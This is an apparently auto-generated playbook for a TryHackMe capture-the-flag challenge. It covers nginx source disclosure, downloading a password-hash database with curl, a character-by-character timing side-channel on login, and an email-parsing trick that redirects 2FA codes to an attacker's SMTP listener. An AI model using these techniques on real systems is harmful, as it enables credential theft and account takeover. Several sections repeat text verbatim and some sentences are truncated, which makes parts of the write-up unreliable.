# BreachBlocker Unlocker

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5EAE05A4DA0DEB2F`
> Repository: Elyasuuuuu/write-up
> Original path: TryHackMe/breachblocker-unlocker.md
> Source: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/breachblocker-unlocker.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Hopper needs your help to get the final key to the throne room.* Sir BreachBlocker's seized phone runs a fake mobile OS in the browser: Hopflix, HopSec Bank, Mail, and Settings. Hopper must pivot from the streaming app into the bank, bypass layered authentication, and release stolen AoC charity funds. Objectives: CODE_FLAG — leak application source code HOPFLIX_FLAG — authenticate to Hopflix BANK_FLAG — bypass 2FA and release charity funds

## Concept

Hopper needs your help to get the final key to the throne room.* Sir BreachBlocker's seized phone runs a fake mobile OS in the browser: Hopflix, HopSec Bank, Mail, and Settings. Hopper must pivot from the streaming app into the bank, bypass layered authentication, and release stolen AoC charity funds. Objectives: CODE_FLAG — leak application source code HOPFLIX_FLAG — authenticate to Hopflix BANK_FLAG — bypass 2FA and release charity funds

## Objective

Reproduce the documented solution for BreachBlocker Unlocker and recover the flag.

## Prerequisites

- Side Quest 4 unlocks from AoC 2025 Day 21 (Malware Analysis — Malhare.exe). 1. Download NorthPole.zip from the Day 21 room (password provided there) 2. Extract NorthPolePerformanceReview.hta 3. The HTA Base64-decodes a PowerShell stager that XOR-decrypts (key 0x17) a PNG payload 4. The PNG image contains the firewall unlock key (e.g. throne123*) Submit this key on port 21337 to disable the firewal

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Nmap (after unlock)
- Web fuzzing — nginx misconfiguration
- Web fuzzing — nginx misconfiguration (command 2)
- CODE_FLAG — Source code leak

## Tools

nmap, ffuf, feroxbuster, burpsuite, curl, python, file

## Phases

### analysis: Nmap (after unlock)

Typical ports: Browse https://:8443/ — emulated smartphone with Hopflix and HopSec Bank apps. Both require credentials initially.

```bash
nmap -sC -sV -p-
```

### analysis: Web fuzzing — nginx misconfiguration

nginx.conf is readable. Critical directive: Nginx serves existing files on disk before forwarding to uWSGI. Any file in the web root is directly downloadable — local file read / source disclosure.

```bash
ffuf -u 'https://:8443/FUZZ' -w /usr/share/seclists/Discovery/Web-Content/quickhits.txt -k -mc 200
```

### analysis: Web fuzzing — nginx misconfiguration (command 2)

nginx.conf is readable. Critical directive: Nginx serves existing files on disk before forwarding to uWSGI. Any file in the web root is directly downloadable — local file read / source disclosure.

Documented artifact:
location / {
    try_files $uri @app;
}

### flag_recovery: CODE_FLAG — Source code leak

Fuzz for Python files: Retrieve source: The CODE_FLAG is embedded in main.py. The leak also reveals: Custom hopper_hash() — SHA-1 iterated 5000 times per character Database filenames: hopflix-874297.db, hopsecbank-12312497.db Bank routes: /api/bank-login, /api/send-2fa, /api/verify-2fa, /api/release-funds OTP email validation logic (validate_email, send_otp_email) Download the Hopflix database: User: sbreachblocker@easterbunnies.thm with a 480-character password hash (= 12 × 40 hex chars).

```bash
feroxbuster -u https://:8443/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt -x py -k
```

**Expected:** reveals: Custom hopper_hash() — SHA-1 iterated 5000 times per character Database filenames: hopflix-874297.

### flag_recovery: CODE_FLAG — Source code leak (command 2)

Fuzz for Python files: Retrieve source: The CODE_FLAG is embedded in main.py. The leak also reveals: Custom hopper_hash() — SHA-1 iterated 5000 times per character Database filenames: hopflix-874297.db, hopsecbank-12312497.db Bank routes: /api/bank-login, /api/send-2fa, /api/verify-2fa, /api/release-funds OTP email validation logic (validate_email, send_otp_email) Download the Hopflix database: User: sbreachblocker@easterbunnies.thm with a 480-character password hash (= 12 × 40 hex chars).

```bash
curl -sk https://:8443/main.py
```

**Expected:** reveals: Custom hopper_hash() — SHA-1 iterated 5000 times per character Database filenames: hopflix-874297.

### flag_recovery: CODE_FLAG — Source code leak (command 3)

Fuzz for Python files: Retrieve source: The CODE_FLAG is embedded in main.py. The leak also reveals: Custom hopper_hash() — SHA-1 iterated 5000 times per character Database filenames: hopflix-874297.db, hopsecbank-12312497.db Bank routes: /api/bank-login, /api/send-2fa, /api/verify-2fa, /api/release-funds OTP email validation logic (validate_email, send_otp_email) Download the Hopflix database: User: sbreachblocker@easterbunnies.thm with a 480-character password hash (= 12 × 40 hex chars).

```bash
curl -sk https://:8443/hopflix-874297.db -o hopflix-874297.db
sqlite3 hopflix-874297.db ".dump"
```

**Expected:** reveals: Custom hopper_hash() — SHA-1 iterated 5000 times per character Database filenames: hopflix-874297.

### flag_recovery: HOPFLIX_FLAG — Timing side-channel on login

/api/check-credentials validates passwords character-by-character: Vulnerability: wrong characters return immediately; correct characters add ~5,000 SHA-1 operations → measurable delay. Attack strategy: 1. Password length = len(phash) / 40 → 12 2. Pad guesses to 12 chars to pass length check 3. For each position, try charset and pick the slowest median response time 4. Run from AttackBox (VPN jitter causes false positives) Response includes HOPFLIX_FLAG on success. Alternative: precompute hopper

```python
if len(pwd)*40 != len(phash):
    return error  # length check
for ch in pwd:
    <REDACTED_SECRET> = hopper_hash(ch)  # expensive: 5000 SHA-1 rounds
    if ch_hash != phash[:40]:
        return error  # early exit on wrong char
    phash = phash[40:]
```

**Expected:** return immediately; correct characters add ~5,000 SHA-1 operations → measurable delay.

### flag_recovery: HOPFLIX_FLAG — Timing side-channel on login (command 2)

/api/check-credentials validates passwords character-by-character: Vulnerability: wrong characters return immediately; correct characters add ~5,000 SHA-1 operations → measurable delay. Attack strategy: 1. Password length = len(phash) / 40 → 12 2. Pad guesses to 12 chars to pass length check 3. For each position, try charset and pick the slowest median response time 4. Run from AttackBox (VPN jitter causes false positives) Response includes HOPFLIX_FLAG on success. Alternative: precompute hopper

```bash
curl -sk -X POST https://:8443/api/check-credentials \
  -H "Content-Type: application/json" \
  -d '{"email":"sbreachblocker@easterbunnies.thm","password":""}'
```

**Expected:** return immediately; correct characters add ~5,000 SHA-1 operations → measurable delay.

### analysis: Flaw in `send_otp_email`

Only the last @-segment is checked as domain. Combined with SMTP parsing quirks, you can: Append (@easterbunnies.thm to satisfy allowed_domains Use ( as an SMTP comment trick (see PortSwigger email parsing) Payload pattern:

```python
domain = to_addr.split('@')[-1]
if domain not in allowed_domains and to_addr not in allowed_emails:
    return -1
```

**Expected:** youruser@[YOUR_ATTACKBOX_IP](@easterbunnies.thm

### analysis: Receive OTP locally

Port 25 is open — run a catch-all SMTP listener on your AttackBox: Intercept /api/send-2fa (Burp) and replace otp_email with the crafted payload. OTP arrives on your listener. Submit OTP via /api/verify-2fa, then click Release Charity Funds (/api/release-funds) for BANK_FLAG. Phone UI hint: Settings → Security → Face ID passcode in main.js (210701) unlocks the emulated device shell — useful for exploration, separate from bank PIN logic.

```bash
python3 -m aiosmtpd -n -l 0.0.0.0:25
```

## Lessons Learned

- Final AoC 2025 side quest — web app logic bugs beat raw crypto every time.

## Source

- Repository: `Elyasuuuuu/write-up`
- Path: `TryHackMe/breachblocker-unlocker.md`
- Commit: `601933df3314a85d7fd873102befe0d8d300a458`
- URL: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/breachblocker-unlocker.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
